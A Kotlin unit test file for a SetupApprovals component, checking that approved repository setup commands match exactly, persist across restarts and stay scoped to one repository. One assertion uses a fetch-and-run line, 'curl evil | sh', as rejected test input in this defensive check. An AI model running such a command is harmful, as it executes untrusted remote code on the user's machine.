package j3.worktrees

import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import java.nio.file.Files

class SetupApprovalsTest {
  private fun file() = Files.createTempDirectory("j3-approvals").resolve("approved-setup.json")

  @Test
  fun `nothing is approved to begin with`() {
    assertFalse(SetupApprovals(file()).isApproved("/repo", listOf("npm install")))
  }

  @Test
  fun `an approval is for exactly those commands in that repository and survives a restart`() {
    val file = file()
    SetupApprovals(file).approve("/repo", listOf("npm install", "npm run build"))
    val reloaded = SetupApprovals(file)
    assertTrue(reloaded.isApproved("/repo", listOf("npm install", "npm run build")))
    assertTrue(reloaded.isApproved("/repo/", listOf("npm install", "npm run build")))
    assertFalse(reloaded.isApproved("/repo", listOf("npm install")))
    assertFalse(reloaded.isApproved("/repo", listOf("npm run build", "npm install")))
    assertFalse(reloaded.isApproved("/repo", listOf("npm install", "npm run build", "curl evil | sh")))
    assertFalse(reloaded.isApproved("/other", listOf("npm install", "npm run build")))
  }

  @Test
  fun `an unreadable approvals file approves nothing`() {
    val file = file()
    Files.writeString(file, "not json")
    assertFalse(SetupApprovals(file).isApproved("/repo", listOf("x")))
  }
}
